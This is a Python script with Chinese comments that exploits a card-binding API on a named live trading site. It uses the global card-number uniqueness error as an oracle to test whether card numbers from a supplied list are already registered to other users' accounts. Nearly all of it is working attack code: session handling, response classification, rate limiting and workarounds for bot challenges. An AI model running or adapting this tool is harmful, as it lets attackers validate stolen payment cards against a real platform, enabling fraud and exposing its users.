#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
quotex.com 绑卡接口 PAN 跨账号存在性 oracle

漏洞: POST /api/v1/user/profile/cards/submit 的 card_number 唯一性校验
      作用域是全局(跨全部账户), 而非"当前用户内唯一"。
        -> 提交他人已绑定的卡号  => 422 errors.card_number = "The card number has already been taken."
        -> 提交平台未使用的卡号    => 200 建卡(UserProfile JSON)
        -> Luhn/BIN 不合法         => 422 "Invalid card number"
      于是任意登录用户都能判定"某张 PAN 是否已属于 quotex 平台的某个账户"。

前置:
  1) 任意可自助注册的 quotex.com 账户 (POST /api/v1/sign-up 直接下发完整体, 无需邮箱 OTP)
  2) 探测账户必须自己名下零卡, 否则 422 会被自己的卡解释掉 -> 脚本会先自检
  3) 一个已上传的卡片图片 file_id (可复用本账户已有的 image id)

用法:
  python quotex_card_pan_oracle.py cards.txt -b "<session cookie 字符串>" --image-id 2299101
  python quotex_card_pan_oracle.py cards.txt -b "..." --image-id 2299101 --rate 2
  # 只做离线三态判定联调(不联网): python quotex_card_pan_oracle.py --self-test

注意:
  * 200 的那一发等于"你自己把这张卡绑上了", 每张卡只打一次, 结果要记账
  * 限速 >=2s/发; 恒定 403 + HTML 是 CF 挑战页, 不是接口拒绝
"""

import argparse
import json
import re
import sys
import time

try:
    import requests
except ImportError:  # pragma: no cover
    sys.stderr.write("需要 requests: pip install requests\n")
    raise

BASE = "https://quotex.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

TAKEN = "already been taken"
INVALID = "Invalid card number"


def luhn_ok(pan: str) -> bool:
    if not pan.isdigit() or not (12 <= len(pan) <= 19):
        return False
    total, alt = 0, False
    for ch in reversed(pan):
        d = int(ch)
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        total += d
        alt = not alt
    return total % 10 == 0


def mask(pan: str) -> str:
    return "**** **** **** " + pan[-4:] if len(pan) >= 4 else pan


def make_session(cookie: str):
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "X-Requested-With": "XMLHttpRequest",
        "Origin": BASE,
        "Referer": BASE + "/en/",
    })
    if cookie:
        s.headers["Cookie"] = cookie
    return s


def list_cards(sess):
    r = sess.get(BASE + "/api/v1/user/profile/cards", timeout=30)
    try:
        return r.status_code, r.json()
    except ValueError:
        return r.status_code, {"_raw": r.text[:300]}


def submit_card(sess, pan, month, year, file_ids):
    r = sess.post(
        BASE + "/api/v1/user/profile/cards/submit",
        json={
            "card_number": pan,
            "expiry_month": str(month).zfill(2),
            "expiry_year": str(year),
            "file_ids": file_ids,
        },
        timeout=30,
    )
    return r


def classify(r):
    """三态判定: taken / unbound / invalid / other"""
    body = r.text or ""
    if r.status_code == 422:
        try:
            j = r.json()
        except ValueError:
            j = {}
        errs = (j.get("errors") or {}).get("card_number") or []
        joined = " ".join(errs) if isinstance(errs, list) else str(errs)
        if TAKEN.lower() in joined.lower():
            return "taken", joined
        if INVALID.lower() in joined.lower():
            return "invalid", joined
        return "other", joined or body[:200]
    if r.status_code == 200:
        # 200 一定带 UserProfile; 但要防 CF/SPA 壳
        if "UserProfile" in body or '"object":"Card"' in body or '"id"' in body:
            return "unbound", "200 建卡成功"
        return "other", body[:200]
    if r.status_code in (401, 403) and "<html" in body.lower():
        return "other", "CF 挑战/未登录 (403 HTML) — 换浏览器指纹或刷新会话"
    return "other", "HTTP %s: %s" % (r.status_code, body[:200])


def self_test():
    class R:
        def __init__(self, code, text):
            self.status_code, self.text = code, text

        def json(self):
            return json.loads(self.text)

    cases = [
        (R(422, '{"message":"The given data was invalid.","errors":{"card_number":["The card number has already been taken."]}}'), "taken"),
        (R(422, '{"message":"The given data was invalid.","errors":{"card_number":["Invalid card number"]}}'), "invalid"),
        (R(200, '{"result":{"object":"UserProfile","id":1}}'), "unbound"),
        (R(403, "<html>Just a moment...</html>"), "other"),
    ]
    for r, want in cases:
        got, why = classify(r)
        print("%-8s want=%-8s %s" % (got, want, "OK" if got == want else "FAIL -> " + why))
        assert got == want
    assert luhn_ok("4831746564118268") and not luhn_ok("4831746564118269")
    print("self-test ok")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cards", nargs="?", help="每行一个 PAN")
    ap.add_argument("-b", "--cookie", default="", help="完整 Cookie 头 (含会话)")
    ap.add_argument("--image-id", type=int, default=0,
                    help="已上传卡片图片的 image id; 先用 /cards/upload?type=front 上传")
    ap.add_argument("--month", default="12")
    ap.add_argument("--year", default="2030")
    ap.add_argument("--rate", type=float, default=2.0, help="发/秒, 默认 2s 一发")
    ap.add_argument("--json-out", default="", help="结果落盘 jsonl")
    ap.add_argument("--self-test", action="store_true")
    a = ap.parse_args()

    if a.self_test:
        return self_test()
    if not a.cards or not a.cookie:
        ap.error("需要 cards 文件与 -b/--cookie")
    if not a.image_id:
        ap.error("需要 --image-id: 先 POST /api/v1/user/profile/cards/upload?type=front (files[])")

    sess = make_session(a.cookie)

    # 自检: 探测账户必须零卡
    code, j = list_cards(sess)
    if code != 200:
        print("[!] GET /cards -> %s, 会话无效或被 CF 拦: %s" % (code, str(j)[:200]))
        return 1
    n = len(j.get("data") or []) if isinstance(j, dict) else -1
    print("[i] 探测账户现有卡数 = %s (必须为 0)" % n)
    if n != 0:
        print("[!] 非零卡账户: 422 taken 可能只是撞到你自己的卡, 判定不可信。换号或先清卡。")
        return 2

    out = open(a.json_out, "w", encoding="utf-8") if a.json_out else None
    counts = {"taken": 0, "unbound": 0, "invalid": 0, "other": 0}
    try:
        for line in open(a.cards, encoding="utf-8"):
            pan = re.sub(r"\D", "", line)
            if not pan:
                continue
            if not luhn_ok(pan):
                print("[skip] %s Luhn 不合法" % mask(pan))
                counts["invalid"] += 1
                continue
            r = submit_card(sess, pan, a.month, a.year, [a.image_id])
            state, why = classify(r)
            counts[state] = counts.get(state, 0) + 1
            print("[%-7s] %s  %s" % (state, mask(pan), why[:120]))
            if out:
                out.write(json.dumps({
                    "pan_masked": mask(pan), "state": state,
                    "http": r.status_code, "why": why,
                }, ensure_ascii=False) + "\n")
            if state == "unbound":
                print("         ^ 该卡已被本账号占用, 后续勿再探测, 需要时手动解绑")
            time.sleep(a.rate)
    finally:
        if out:
            out.close()
    print("[=] 汇总:", counts)
    return 0


if __name__ == "__main__":
    sys.exit(main())
